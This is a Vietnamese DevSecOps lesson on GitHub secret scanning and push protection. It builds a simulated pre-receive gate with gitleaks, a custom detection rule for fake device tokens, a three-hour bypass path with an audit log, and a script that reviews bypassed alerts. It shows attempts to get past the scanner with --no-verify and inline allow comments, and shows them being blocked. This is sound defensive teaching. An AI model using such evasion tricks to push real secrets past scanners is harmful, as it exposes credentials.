# Bật secret scanning + push protection cho MỘT repo bạn làm admin, rồi đọc lại trạng thái.
set -euo pipefail
repo="&#36;{1:?cách dùng: ./bat-push-protection.sh OWNER/REPO}"

gh api --method PATCH "repos/$repo" --silent --input - &lt;&lt;'JSON'
{ "security_and_analysis": {
    "secret_scanning": { "status": "enabled" },
    "secret_scanning_push_protection": { "status": "enabled" } } }
JSON

gh api "repos/$repo" --jq '.security_and_analysis'</code></pre>
<div class="callout warn"><p><strong>Chưa chạy trong bài (máy soạn không gọi tài khoản GitHub nào) — trên máy bạn, cần thấy:</strong> chạy <code>chmod +x dso24/bat-push-protection.sh</code> rồi <code>dso24/bat-push-protection.sh OWNER/REPO</code> với repo bạn làm admin. Lệnh đọc lại phải cho thấy <code>secret_scanning</code> và <code>secret_scanning_push_protection</code> ở trạng thái <code>enabled</code>. <strong>Đạt khi:</strong> hai mục đó bật. Nếu bị từ chối, kiểm gói và quyền của bạn. Script chỉ được kiểm bằng shellcheck ở đây.</p></div>

<h3>Lần đẩy bị chặn: đọc gì, sửa thế nào</h3>
<p>Khi bị chặn từ dòng lệnh, GitHub trả về loại khoá, commit và vị trí (tệp, dòng), kèm một đường dẫn để xin cho qua. Mỗi lần nó hiện tối đa <strong>năm</strong> khoá. Điểm quyết định cách sửa: khoá nằm ở <strong>commit mới nhất</strong> hay <strong>commit cũ hơn</strong> trong loạt chưa đẩy.</p>
<div class="lz-map"><div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">Đọc vị trí</div><div class="lz-nsub">Commit nào, tệp nào. Chạy <code>git log</code> để biết nó đứng thứ mấy.</div></div></div><div class="lz-node"><span class="lz-badge">2a</span><div class="lz-nbody"><div class="lz-ntitle">Commit mới nhất</div><div class="lz-nsub">Bỏ khoá khỏi tệp → <code>git commit --amend --all</code> → <code>git push</code>.</div></div></div><div class="lz-node"><span class="lz-badge">2b</span><div class="lz-nbody"><div class="lz-ntitle">Commit cũ hơn</div><div class="lz-nsub"><code>git rebase -i MÃ-COMMIT~1</code>, đổi <code>pick</code> thành <code>edit</code> ở commit đầu tiên có khoá, sửa, amend, <code>git rebase --continue</code>.</div></div></div><div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">Hỏi: khoá đã đi đâu chưa?</div><div class="lz-nsub">Nếu từng đẩy lên nơi khác, dán vào chat, hay nằm trong log thì vẫn phải thu hồi.</div></div></div></div>
<p><strong>Rebase</strong> (viết lại một chuỗi commit) chỉ an toàn thoải mái với commit chưa ai khác kéo về. Commit vừa bị chặn thì đúng là chưa lên kho.</p>

<h3>Chạy thử bước 1: tự dựng một cửa chặn để thấy cơ chế</h3>
<p>Không cần tài khoản GitHub. Git có hook phía kho nhận tên <strong>pre-receive</strong> (chạy trước khi nhận): nó chạy trên máy giữ kho, và thoát khác 0 là cả lần đẩy bị từ chối. Ta ghép nó với gitleaks. Đây là <strong>mô phỏng</strong>, không phải push protection của GitHub.</p>
<p>Cần Node 22, git, gitleaks 8.30.1 từ <a href="/courses/devsecops/learn?lessonSlug=dso-0-1-lab">lab 0.1</a>. Tạo thư mục <code>dso24/</code>, chép các tệp vào, chạy lệnh từ thư mục cha. Hàm <code>zlib.crc32</code> cần Node 22.2 trở lên. Đã chạy trên macOS; trên Windows hãy dùng WSL. Mọi khoá đều <strong>giả</strong>, sinh ngẫu nhiên lúc chạy.</p>
<p>📄 <code>dso24/lib.mjs</code></p>
<pre><code class="language-javascript">// Đồ dùng chung: token thiết bị GIẢ của LabFlow và git không đọc cấu hình máy bạn.
import crypto from 'node:crypto';
import zlib from 'node:zlib';
import { spawnSync } from 'node:child_process';

const ABC = '0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz';
export const rand = (n) =&gt; Array.from({ length: n }, () =&gt; ABC[crypto.randomInt(62)]).join('');

// 6 ký tự cuối là CRC32 của phần ngẫu nhiên, viết theo cơ số 62
export function checksum(body) {
  let n = zlib.crc32(body);
  let out = '';
  for (let i = 0; i &lt; 6; i++) { out = ABC[n % 62] + out; n = Math.floor(n / 62); }
  return out;
}
export function newToken() {
  const body = rand(30);
  return 'lf_' + 'dev_' + body + checksum(body);
}
export const validChecksum = (t) =&gt; checksum(t.slice(7, -6)) === t.slice(-6);
export const mask = (t) =&gt; t.slice(0, 7) + '****';
export const sha256 = (s) =&gt; crypto.createHash('sha256').update(s).digest('hex');

export const gitEnv = {
  ...process.env, GIT_CONFIG_GLOBAL: '/dev/null', GIT_CONFIG_NOSYSTEM: '1',
  GIT_AUTHOR_NAME: 'lab', GIT_AUTHOR_EMAIL: 'lab@example.invalid',
  GIT_COMMITTER_NAME: 'lab', GIT_COMMITTER_EMAIL: 'lab@example.invalid',
};
export const run = (cwd, cmd, args, extra = {}) =&gt;
  spawnSync(cmd, args, { cwd, env: { ...gitEnv, ...extra }, encoding: 'utf8' });</code></pre>
<p>📄 <code>dso24/gitleaks.toml</code> — giữ bộ quy tắc mặc định, thêm quy tắc cho khoá thiết bị IoT của LabFlow (đặt phòng lab, mượn thiết bị):</p>
<pre><code class="language-text">title = "LabFlow"

[extend]
useDefault = true

[[rules]]
id = "labflow-device-token"
description = "Token thiet bi IoT cua LabFlow"
regex = '''&#92;b(lf_dev_[0-9A-Za-z]{36})&#92;b'''
secretGroup = 1
keywords = ["lf_dev_"]</code></pre>
<p>📄 <code>dso24/pre-receive.mjs</code> — cái cổng. Nó nhận từng dòng "mã cũ, mã mới, tên ref", chỉ quét phần commit mới. Cấu hình được đọc từ thư mục của cổng, <strong>không</strong> từ nội dung người ta đẩy lên.</p>
<pre><code class="language-javascript">// "Push protection" TỰ VIẾT, chạy ở phía kho nhận (không phải của GitHub).
import fs from 'node:fs';
import path from 'node:path';
import { spawnSync } from 'node:child_process';
import { sha256 } from './lib.mjs';

const state = process.env.LAB_STATE;
const user = process.env.LAB_USER ?? 'cuong';
const now = Date.now() + Number(process.env.LAB_HOURS_LATER ?? 0) * 3_600_000;
const config = path.join(import.meta.dirname, 'gitleaks.toml');
const read = (f) =&gt; (fs.existsSync(f) ? JSON.parse(fs.readFileSync(f, 'utf8')) : []);
const allowed = read(path.join(state, 'allow.json'));
const blocked = [];

for (const line of fs.readFileSync(0, 'utf8').trim().split('&#92;n')) {
  const [oldSha, newSha] = line.split(' ');
  if (/^0+$/.test(newSha)) continue;                      // xoá nhánh: không có gì để quét
  const range = /^0+$/.test(oldSha) ? &#96;&#36;{newSha} --not --all&#96; : &#96;&#36;{oldSha}..&#36;{newSha}&#96;;
  const r = spawnSync('gitleaks', ['git', '.', '--config', config, &#96;--log-opts=--diff-merges=first-parent &#36;{range}&#96;,
    '--ignore-gitleaks-allow', '--no-banner', '--log-level', 'error', '--exit-code', '7',
    '--report-format', 'json', '--report-path', '-'], { encoding: 'utf8' });
  if (r.status !== 0 &amp;&amp; r.status !== 7) {                 // máy quét hỏng thì TỪ CHỐI
    console.log(&#96;TỪ CHỐI: không quét được (gitleaks &#36;{r.status ?? 'không chạy'})&#96;);
    process.exit(1);
  }
  for (const f of JSON.parse(r.stdout || '[]')) {
    const id = sha256(f.Secret).slice(0, 12);             // chỉ giữ dấu vân tay, không giữ khoá
    const pass = allowed.some((a) =&gt; a.id === id &amp;&amp; a.user === user &amp;&amp; a.until &gt; now);
    if (!pass) blocked.push({ id, rule: f.RuleID, at: &#96;&#36;{f.File}:&#36;{f.StartLine}&#96;, commit: f.Commit.slice(0, 7) });
  }
}
if (blocked.length === 0) process.exit(0);

fs.writeFileSync(path.join(state, 'blocked.json'), JSON.stringify(blocked.map((b) =&gt; ({ ...b, user }))));
console.log('PUSH BỊ CHẶN — phát hiện bí mật trong commit đang đẩy');
for (const b of blocked.slice(0, 5)) {
  console.log(&#96;  &#36;{b.rule}  commit &#36;{b.commit}  &#36;{b.at}&#96;);
  console.log(&#96;  muốn cho qua: node dso24/allow.mjs &#36;{b.id} &lt;lý do&gt;&#96;);
}
process.exit(1);</code></pre>
<p>📄 <code>dso24/allow.mjs</code> — đường "cho qua". Ba lý do và hạn ba giờ chép theo tài liệu GitHub.</p>
<pre><code class="language-javascript">// Cho qua một lần chặn: phải đúng người đẩy, có lý do, có hạn 3 giờ, có nhật ký.
import fs from 'node:fs';
import path from 'node:path';

const REASONS = { used_in_tests: 'đóng', false_positive: 'đóng', will_fix_later: 'MỞ' };
const [id, reason] = process.argv.slice(2);
const state = process.env.LAB_STATE;
const user = process.env.LAB_USER ?? 'cuong';
const file = (n) =&gt; path.join(state, n);
const read = (n) =&gt; (fs.existsSync(file(n)) ? JSON.parse(fs.readFileSync(file(n), 'utf8')) : []);

const hit = read('blocked.json').find((b) =&gt; b.id === id &amp;&amp; b.user === user);
if (!hit) { console.log(&#96;404: không có lần chặn &#36;{id} của người dùng &#36;{user}&#96;); process.exit(1); }
if (!(reason in REASONS)) { console.log(&#96;lý do phải là: &#36;{Object.keys(REASONS).join(' | ')}&#96;); process.exit(1); }

const until = Date.now() + 3 * 3_600_000;
fs.writeFileSync(file('allow.json'), JSON.stringify([...read('allow.json'), { id, user, reason, until }]));
fs.appendFileSync(file('audit.jsonl'), JSON.stringify({
  action: 'bypass', user, reason, rule: hit.rule, at: hit.at, commit: hit.commit, alert: REASONS[reason],
}) + '&#92;n');
console.log(&#96;đã cho &#36;{user} đẩy lại trong 3 giờ; cảnh báo tạo ra ở trạng thái &#36;{REASONS[reason]}&#96;);</code></pre>
<p>📄 <code>dso24/01-chan-push.mjs</code> — kịch bản đóng vai người trong nhóm:</p>
<pre><code class="language-javascript">// Dựng "máy chủ Git" cục bộ có pre-receive, rồi đẩy như một người trong nhóm LabFlow.
import fs from 'node:fs';
import path from 'node:path';
import { run, newToken } from './lib.mjs';

const root = path.resolve('tmp/dso24/push');
fs.rmSync(root, { recursive: true, force: true });
const state = path.join(root, 'state');
const server = path.join(root, 'server.git');
const work = path.join(root, 'labflow');
fs.mkdirSync(state, { recursive: true });
run(root, 'git', ['init', '-q', '--bare', '-b', 'main', server]);
const script = path.join(import.meta.dirname, 'pre-receive.mjs');
fs.writeFileSync(path.join(server, 'hooks/pre-receive'),
  &#96;#!/bin/sh&#92;nexec "&#36;{process.execPath}" "&#36;{script}"&#92;n&#96;, { mode: 0o755 });
run(root, 'git', ['clone', '-q', server, work]);

const git = (...a) =&gt; {
  const r = run(work, 'git', a);
  if (r.status !== 0) throw new Error(&#96;git &#36;{a.join(' ')}: &#36;{r.stderr}&#96;);
  return r.stdout.trim();
};
const commit = (file, text, msg) =&gt; {
  fs.writeFileSync(path.join(work, file), text);
  git('add', '-A'); git('commit', '-qm', msg);
};
const lab = (extra) =&gt; ({ LAB_STATE: state, ...extra });
function push(label, args = [], extra = {}) {
  const r = run(work, 'git', ['push', 'origin', 'main', ...args], lab(extra));
  console.log(&#96;&#92;n== &#36;{label} → &#36;{r.status === 0 ? 'ĐẨY ĐƯỢC' : 'BỊ TỪ CHỐI'}&#96;);
  const said = r.stderr.split('&#92;n').filter((l) =&gt; l.startsWith('remote:'));
  for (const l of said) console.log(l.trimEnd());
  return said.join('&#92;n').match(/allow&#92;.mjs (&#92;w+)/)?.[1];
}
function allow(id, reason, user = 'cuong') {
  const r = run(root, process.execPath, [path.join(import.meta.dirname, 'allow.mjs'), id, reason],
    lab({ LAB_USER: user }));
  console.log(&#96;&#92;n== &#36;{user} chạy allow.mjs (&#36;{reason})&#92;n&#36;{r.stdout.trim().replace(id, '&lt;id&gt;')}&#96;);
}
const device = (t) =&gt; &#96;export const DEVICE_TOKEN = "&#36;{t}";&#92;n&#96;;
const fromEnv = 'export const DEVICE_TOKEN = process.env.DEVICE_TOKEN;&#92;n';

console.log('MÔ PHỎNG (không phải GitHub push protection thật) — git và gitleaks chạy thật, luật bỏ qua viết theo tài liệu GitHub');
commit('app.js', 'export const ok = true;&#92;n', 'init');
push('1. commit sạch');

commit('device.js', device(newToken()), 'add iot client');
push('2. khoá nằm ở commit mới nhất');
push('3. thử lại với --no-verify', ['--no-verify']);
fs.writeFileSync(path.join(work, 'device.js'), fromEnv);
git('commit', '-qa', '--amend', '--no-edit');
push('4. sửa tệp rồi commit --amend');

commit('mqtt.js', device(newToken()), 'add mqtt');
commit('mqtt.js', fromEnv, 'read token from env');
push('5. xoá khoá bằng commit SAU');
git('reset', '-q', '--soft', 'origin/main');
git('commit', '-qm', 'add mqtt, token from env');
push('6. gộp lại các commit chưa đẩy');

commit('device.test.js', device(newToken()), 'add test fixture');
const id = push('7. khoá giả cho test');
allow(id, 'used_in_tests', 'ban-cung-nhom');
allow(id, 'used_in_tests');
push('8. đẩy lại sau 4 giờ', [], { LAB_HOURS_LATER: '4' });
push('9. đẩy lại ngay');

commit('db.js', 'export const DB_PASSWORD = "labflow2026";&#92;n', 'add db config');
push('10. mật khẩu tự đặt, không theo mẫu nào');

git('switch', '-qc', 'feature/ota');
commit('ota.js', device(newToken()).replace('&#92;n', ' // gitleaks:allow&#92;n'), 'add ota');
const r = run(work, 'git', ['push', 'origin', 'feature/ota'], lab());
console.log(&#96;&#92;n== 11. nhánh MỚI, dòng khoá gắn gitleaks:allow → &#36;{r.status === 0 ? 'ĐẨY ĐƯỢC' : 'BỊ TỪ CHỐI'}&#96;);
console.log(r.stderr.split('&#92;n').find((l) =&gt; l.includes('labflow'))?.trimEnd() ?? '(không có dòng nào từ máy chủ)');

console.log('&#92;n== state/audit.jsonl');
console.log(fs.readFileSync(path.join(state, 'audit.jsonl'), 'utf8').trim());</code></pre>
<pre><code class="language-bash">node dso24/01-chan-push.mjs</code></pre>
<div class="out">MÔ PHỎNG (không phải GitHub push protection thật) — git và gitleaks chạy thật, luật bỏ qua viết theo tài liệu GitHub

== 1. commit sạch → ĐẨY ĐƯỢC

== 2. khoá nằm ở commit mới nhất → BỊ TỪ CHỐI
remote: PUSH BỊ CHẶN — phát hiện bí mật trong commit đang đẩy
remote:   labflow-device-token  commit ddc324b  device.js:1
remote:   muốn cho qua: node dso24/allow.mjs db5fd67f3e82 &lt;lý do&gt;

== 3. thử lại với --no-verify → BỊ TỪ CHỐI
remote: PUSH BỊ CHẶN — phát hiện bí mật trong commit đang đẩy
remote:   labflow-device-token  commit ddc324b  device.js:1
remote:   muốn cho qua: node dso24/allow.mjs db5fd67f3e82 &lt;lý do&gt;

== 4. sửa tệp rồi commit --amend → ĐẨY ĐƯỢC

== 5. xoá khoá bằng commit SAU → BỊ TỪ CHỐI
remote: PUSH BỊ CHẶN — phát hiện bí mật trong commit đang đẩy
remote:   labflow-device-token  commit 8142d3a  mqtt.js:1
remote:   muốn cho qua: node dso24/allow.mjs 0715c95158b2 &lt;lý do&gt;

== 6. gộp lại các commit chưa đẩy → ĐẨY ĐƯỢC

== 7. khoá giả cho test → BỊ TỪ CHỐI
remote: PUSH BỊ CHẶN — phát hiện bí mật trong commit đang đẩy
remote:   labflow-device-token  commit c47b1dd  device.test.js:1
remote:   muốn cho qua: node dso24/allow.mjs 9ae9db059dbb &lt;lý do&gt;

== ban-cung-nhom chạy allow.mjs (used_in_tests)
404: không có lần chặn &lt;id&gt; của người dùng ban-cung-nhom

== cuong chạy allow.mjs (used_in_tests)
đã cho cuong đẩy lại trong 3 giờ; cảnh báo tạo ra ở trạng thái đóng

== 8. đẩy lại sau 4 giờ → BỊ TỪ CHỐI
remote: PUSH BỊ CHẶN — phát hiện bí mật trong commit đang đẩy
remote:   labflow-device-token  commit c47b1dd  device.test.js:1
remote:   muốn cho qua: node dso24/allow.mjs 9ae9db059dbb &lt;lý do&gt;

== 9. đẩy lại ngay → ĐẨY ĐƯỢC

== 10. mật khẩu tự đặt, không theo mẫu nào → ĐẨY ĐƯỢC

== 11. nhánh MỚI, dòng khoá gắn gitleaks:allow → BỊ TỪ CHỐI
remote:   labflow-device-token  commit 7e695e3  ota.js:1

== state/audit.jsonl
{"action":"bypass","user":"cuong","reason":"used_in_tests","rule":"labflow-device-token","at":"device.test.js:1","commit":"c47b1dd","alert":"đóng"}</div>
<p>Dòng "muốn cho qua" trong đầu ra được kịch bản tự chạy giúp ở lượt 7. Muốn tự gõ <code>allow.mjs</code> sau khi kịch bản đã chạy xong thì <strong>đừng chép id in ở lượt 2, 5 hay 7</strong>: mỗi lần chặn ghi đè <code>blocked.json</code>, nên tệp chỉ còn lần chặn cuối (lượt 11), và id cũ sẽ nhận <code>404</code>. Id của lượt 11 không được in ra, hãy đọc nó từ tệp:</p>
<pre><code class="language-bash">cat tmp/dso24/push/state/blocked.json                          <span class="tok-comment"># chép giá trị của trường "id"</span>
LAB_STATE=tmp/dso24/push/state node dso24/allow.mjs ID used_in_tests   <span class="tok-comment"># thay ID bằng giá trị vừa chép</span></code></pre>
<p>Đọc theo từng lượt:</p>
<table><thead><tr><th>Lượt</th><th>Điều rút ra</th></tr></thead><tbody>
<tr><td>2 và 3</td><td>Lượt 3 chỉ chứng minh: cờ phía client không tác động tới <code>pre-receive</code> ở máy nhận. Demo không cài hook nào ở máy đẩy.</td></tr>
<tr><td>4</td><td>Khoá ở commit mới nhất: amend là đủ.</td></tr>
<tr><td>5</td><td>Commit sau xoá khoá, nhưng commit trước vẫn mang nó đi cùng lần đẩy. Vẫn bị chặn.</td></tr>
<tr><td>6</td><td><code>git reset --soft origin/main</code> giữ nguyên tệp, gộp các commit chưa đẩy thành một. Cách này đơn giản hơn rebase nhưng mất cách chia commit.</td></tr>
<tr><td>7–9</td><td>Người khác không cho qua hộ được; quyền cho qua hết hạn sau ba giờ. (Lượt 8 giả lập "4 giờ sau" bằng biến <code>LAB_HOURS_LATER</code>.)</td></tr>
<tr><td>10</td><td>Mật khẩu tự đặt lọt qua: máy chỉ chặn thứ nó có mẫu.</td></tr>
<tr><td>11</td><td>Chú thích <code>gitleaks:allow</code> do người đẩy tự viết không có tác dụng nhờ cờ <code>--ignore-gitleaks-allow</code>.</td></tr>
</tbody></table>
<p><strong>Cùng tên <code>--no-verify</code>, hai tác dụng khác nhau.</strong> Cờ này chỉ bỏ hook của đúng lệnh mang nó:</p>
<table><thead><tr><th>Lệnh</th><th>Bỏ hook nào trên máy bạn</th><th>Hook pre-commit của bài 2.2</th></tr></thead><tbody>
<tr><td><code>git commit --no-verify</code></td><td><code>pre-commit</code> (và <code>commit-msg</code>)</td><td><strong>Bị bỏ</strong>: khoá vào được commit</td></tr>
<tr><td><code>git push --no-verify</code></td><td>chỉ <code>pre-push</code></td><td>Không liên quan: nó đã chạy từ lúc commit</td></tr>
</tbody></table>
<p>Ví dụ: pre-commit chặn bạn, bạn gõ <code>git commit --no-verify</code> rồi <code>git push</code>. Khoá đã qua được máy bạn, và lúc này chỉ còn cổng ở máy nhận. Cả hai cờ đều không chạm tới cổng đó.</p>
<p>Mô phỏng này <strong>bỏ qua</strong>: GitHub dùng bộ mẫu riêng, cho qua bằng trang web (mở đường dẫn, đúng tài khoản đã đẩy), còn chặn cả sửa trên giao diện web, tải tệp lên, REST API. Mô phỏng cũng không có giới hạn kích thước hay thời gian.</p>

<h3>Bỏ qua có lý do, và có nhật ký</h3>
<p><strong>Bypass</strong> (bỏ qua lớp chặn) là cần thiết: đôi khi chuỗi đó đúng là khoá giả cho test. Mặc định, <strong>ai có quyền ghi repo cũng tự bỏ qua được</strong>, chỉ cần chọn lý do. Sau đó đẩy lại trong vòng ba giờ.</p>
<table><thead><tr><th>Nút trên GitHub</th><th>Nghĩa</th><th>Cảnh báo được tạo</th></tr></thead><tbody>
<tr><td>It's used in tests</td><td>Dùng cho test</td><td>Đóng, kết luận "used in tests"</td></tr>
<tr><td>It's a false positive</td><td>Báo nhầm, không phải khoá</td><td>Đóng, kết luận "false positive"</td></tr>
<tr><td>I'll fix it later</td><td>Sẽ sửa sau</td><td><strong>Mở</strong>, nằm chờ người xử lý</td></tr>
</tbody></table>
<p>Một chỗ dễ sót: nếu chỉ có push protection <strong>cho người dùng</strong> (repo chưa bật), việc bỏ qua <strong>không tạo cảnh báo nào</strong>. Muốn có dấu vết phải bật ở mức repo.</p>
<p>Đội cần chặt hơn dùng <strong>delegated bypass</strong> (uỷ quyền việc cho qua): người đẩy chỉ <em>xin</em>, người được chỉ định mới <em>duyệt</em>. Yêu cầu hết hạn sau 7 ngày. Người duyệt gồm chủ tổ chức, security manager, và đội hoặc vai trò được thêm vào danh sách. Còn <strong>exemption</strong> (miễn kiểm) cho một tác nhân bỏ qua hẳn việc quét; tài liệu dành nó cho tự động hoá đáng tin như bot di trú dữ liệu.</p>
<div class="lz-flow"><div class="lz-step"><span class="lz-k">Người đẩy</span><span class="lz-t">Bị chặn, gửi yêu cầu</span><span class="lz-d">Viết rõ chuỗi là gì và vì sao cần đẩy.</span></div><div class="lz-step"><span class="lz-k">Người duyệt</span><span class="lz-t">Duyệt hoặc từ chối</span><span class="lz-d">Kiểm khoá có thật không, còn sống không.</span></div><div class="lz-step"><span class="lz-k">Nhật ký</span><span class="lz-t">Audit log + cảnh báo</span><span class="lz-d">Ai xin, ai duyệt, khi nào.</span></div></div>
<p><strong>Audit log</strong> (nhật ký kiểm toán) của tổ chức có sự kiện <code>secret_scanning_push_protection.bypass</code>. REST API của cảnh báo có các trường <code>push_protection_bypassed</code>, <code>push_protection_bypassed_by</code>, <code>push_protection_bypassed_at</code>, <code>resolution</code> và <code>validity</code> (khoá còn hiệu lực không: <code>active</code>, <code>inactive</code>, <code>unknown</code>).</p>
<div class="callout warn"><p><strong><code>validity</code> không tự có.</strong> Phải bật <strong>validity checks</strong> (kiểm hiệu lực): repo → Settings → Advanced Security → Secret Protection → Validity checks → Enable (chủ tổ chức hoặc admin doanh nghiệp bật được cho nhiều repo). Không phải loại khoá nào cũng kiểm được. <code>unknown</code> <strong>không có nghĩa là khoá đã chết</strong>, chỉ là chưa biết. Ví dụ khoá <code>lf_dev_</code> của bạn khớp mẫu tuỳ chỉnh: đừng chờ GitHub nói nó còn sống hay không, hãy tra ở hệ thống phát hành khoá.</p></div>
<p>Có nhật ký mà không ai đọc thì vô dụng. Viết một lượt rà định kỳ:</p>
<p>📄 <code>dso24/lay-canh-bao.sh</code> — tham số <code>hide_secret=true</code> để tệp tải về không chứa giá trị khoá:</p>
<pre><code class="language-bash">#!/usr/bin/env bash
# Tải cảnh báo, KHÔNG kèm giá trị khoá, mỗi dòng một JSON.
set -euo pipefail
repo="&#36;{1:?cách dùng: ./lay-canh-bao.sh OWNER/REPO}"
gh api --paginate "repos/$repo/secret-scanning/alerts?per_page=100&amp;hide_secret=true" &#92;
  --jq '.[] | @json' &gt; alerts.ndjson</code></pre>
<div class="callout warn"><p><strong>Chưa chạy trong bài (máy soạn không gọi tài khoản GitHub nào) — trên máy bạn, cần thấy:</strong> sau <code>chmod +x dso24/lay-canh-bao.sh</code> và <code>dso24/lay-canh-bao.sh OWNER/REPO</code>, tệp <code>alerts.ndjson</code> mỗi dòng một cảnh báo, không có trường chứa giá trị khoá. Token loại classic cần phạm vi <code>repo</code> hoặc <code>security_events</code>. <strong>Đạt khi:</strong> số dòng khớp số cảnh báo bạn thấy trên web (tính cả đã đóng).</p></div>
<p>📄 <code>dso24/ra-bypass.mjs</code></p>
<pre><code class="language-javascript">// Rà nhật ký bỏ qua: đọc cảnh báo (mỗi dòng một JSON, tên trường theo REST API của GitHub).
import fs from 'node:fs';

const [file, nowArg] = process.argv.slice(2);
const now = nowArg ? Date.parse(nowArg) : Date.now();
const alerts = fs.readFileSync(file, 'utf8').split('&#92;n').filter(Boolean).map((l) =&gt; JSON.parse(l));
if (alerts.some((a) =&gt; 'secret' in a)) console.log('CẢNH BÁO: tệp chứa cả giá trị khoá — thêm hide_secret=true');

let todo = 0;
const manual = [];
for (const a of alerts) {
  const why = [];
  if (a.state === 'open') why.push('còn mở');
  if (a.validity === 'active' &amp;&amp; a.resolution !== 'revoked') why.push('khoá còn sống');
  if (why.length === 0) {
    // đã đóng sau bypass mà chưa biết khoá sống hay chết: liệt kê cho người rà
    if (a.push_protection_bypassed &amp;&amp; a.resolution !== 'revoked' &amp;&amp; !['active', 'inactive'].includes(a.validity)) manual.push(a);
    continue;
  }
  todo++;
  const who = a.push_protection_bypassed
    ? &#96;bỏ qua bởi &#36;{a.push_protection_bypassed_by.login}, &#96; +
      &#96;&#36;{Math.floor((now - Date.parse(a.push_protection_bypassed_at)) / 86_400_000)} ngày trước&#96;
    : 'không qua bypass';
  console.log(&#96;#&#36;{a.number} &#36;{a.secret_type} | &#36;{a.resolution ?? 'chưa kết luận'} | &#36;{who} | &#36;{why.join(', ')}&#96;);
}
console.log(&#96;&#36;{todo}/&#36;{alerts.length} cảnh báo cần người nhận việc&#96;);
for (const a of manual) {
  console.log(&#96;xem tay: #&#36;{a.number} &#36;{a.secret_type} | &#36;{a.resolution} | bỏ qua bởi &#36;{a.push_protection_bypassed_by?.login} | validity unknown&#96;);
}
process.exitCode = todo ? 1 : 0;</code></pre>
<p>📄 <code>dso24/alerts.mau.ndjson</code> — bốn cảnh báo <strong>tự viết</strong> để tập đọc:</p>
<pre><code class="language-json">{"number":1,"state":"resolved","resolution":"used_in_tests","secret_type":"labflow_device_token","validity":"unknown","push_protection_bypassed":true,"push_protection_bypassed_by":{"login":"dev-a"},"push_protection_bypassed_at":"2026-12-01T03:10:00Z"}
{"number":2,"state":"open","resolution":null,"secret_type":"github_personal_access_token","validity":"active","push_protection_bypassed":true,"push_protection_bypassed_by":{"login":"dev-b"},"push_protection_bypassed_at":"2026-12-04T09:00:00Z"}
{"number":3,"state":"open","resolution":null,"secret_type":"labflow_device_token","validity":"unknown","push_protection_bypassed":false,"push_protection_bypassed_by":null,"push_protection_bypassed_at":null}
{"number":4,"state":"resolved","resolution":"false_positive","secret_type":"github_personal_access_token","validity":"active","push_protection_bypassed":true,"push_protection_bypassed_by":{"login":"dev-a"},"push_protection_bypassed_at":"2026-12-07T16:30:00Z"}</code></pre>
<p>📄 <code>dso24/04-ra-bypass.mjs</code> — chạy script trên với dữ liệu mẫu và mốc "bây giờ" cố định, để bạn ra đúng kết quả này:</p>
<pre><code class="language-javascript">// MÔ PHỎNG dữ liệu: alerts.mau.ndjson tự viết, KHÔNG lấy từ GitHub.
import path from 'node:path';
import { run } from './lib.mjs';
const here = import.meta.dirname;
console.log('MÔ PHỎNG (dữ liệu tự viết, không phải GitHub thật) — tên trường theo REST API secret scanning');
const r = run(here, process.execPath, [path.join(here, 'ra-bypass.mjs'), 'alerts.mau.ndjson', '2026-12-08T00:00:00Z']);
process.stdout.write(r.stdout + r.stderr);
console.log(&#96;mã thoát: &#36;{r.status}&#96;);</code></pre>
<pre><code class="language-bash">node dso24/04-ra-bypass.mjs</code></pre>
<div class="out">MÔ PHỎNG (dữ liệu tự viết, không phải GitHub thật) — tên trường theo REST API secret scanning
#2 github_personal_access_token | chưa kết luận | bỏ qua bởi dev-b, 3 ngày trước | còn mở, khoá còn sống
#3 labflow_device_token | chưa kết luận | không qua bypass | còn mở
#4 github_personal_access_token | false_positive | bỏ qua bởi dev-a, 0 ngày trước | khoá còn sống
3/4 cảnh báo cần người nhận việc
xem tay: #1 labflow_device_token | used_in_tests | bỏ qua bởi dev-a | validity unknown
mã thoát: 1</div>
<p>Hãy nhìn <code>#4</code>: ai đó chọn "false positive" nhưng khoá lại <code>active</code>. Cảnh báo đã đóng, danh sách "đang mở" không còn thấy nó. Đây là lượt bỏ qua phải rà đầu tiên. Script thoát mã 1 khi còn việc, nên đặt vào lịch chạy được.</p>
<p>Còn <code>#1</code> nằm ở nhóm "xem tay": đã đóng sau một lượt bỏ qua, nhưng <code>validity</code> là <code>unknown</code>. Nếu chưa bật validity checks, một ca giống <code>#4</code> cũng sẽ rơi vào nhóm này, nên người rà phải mở từng cái và kiểm với nơi phát hành khoá. Nhóm này không làm script thoát mã 1, vì chuỗi giả cho test có thể <code>unknown</code> mãi và lịch chạy sẽ đỏ mãi.</p>
<p>Rà dữ liệu thật vừa tải bằng <code>lay-canh-bao.sh</code>: đưa tệp đó cho cùng script, không kèm mốc thời gian (script lấy giờ hiện tại). Chạy từ đúng thư mục bạn đã chạy lệnh tải:</p>
<pre><code class="language-bash">node dso24/ra-bypass.mjs alerts.ndjson      <span class="tok-comment"># tệp do lay-canh-bao.sh tạo ra</span></code></pre>
<div class="pitfall co-tieu-de"><p><strong>Bẫy — "Tôi chọn I'll fix it later rồi, tính sau."</strong> Từ lúc đó khoá nằm trong lịch sử repo. Cảnh báo mở không tự thu hồi gì cả. Cách tránh: bỏ qua với khoá thật đồng nghĩa mở việc thu hồi ngay trong ngày, có người nhận. Và đừng chọn "false positive" chỉ để cảnh báo biến mất.</p></div>

<h3>Đối tác tự thu hồi khoá: cơ chế, và giới hạn</h3>
<p><strong>Chương trình đối tác</strong> (secret scanning partner program): nhà phát hành khoá đăng ký với GitHub mẫu nhận khoá của họ và một địa chỉ nhận tin. Khi khoá khớp mẫu lộ ở nơi công khai, GitHub gửi cho họ. Giống như ai nhặt được thẻ ngân hàng của bạn thì báo thẳng ngân hàng khoá thẻ.</p>
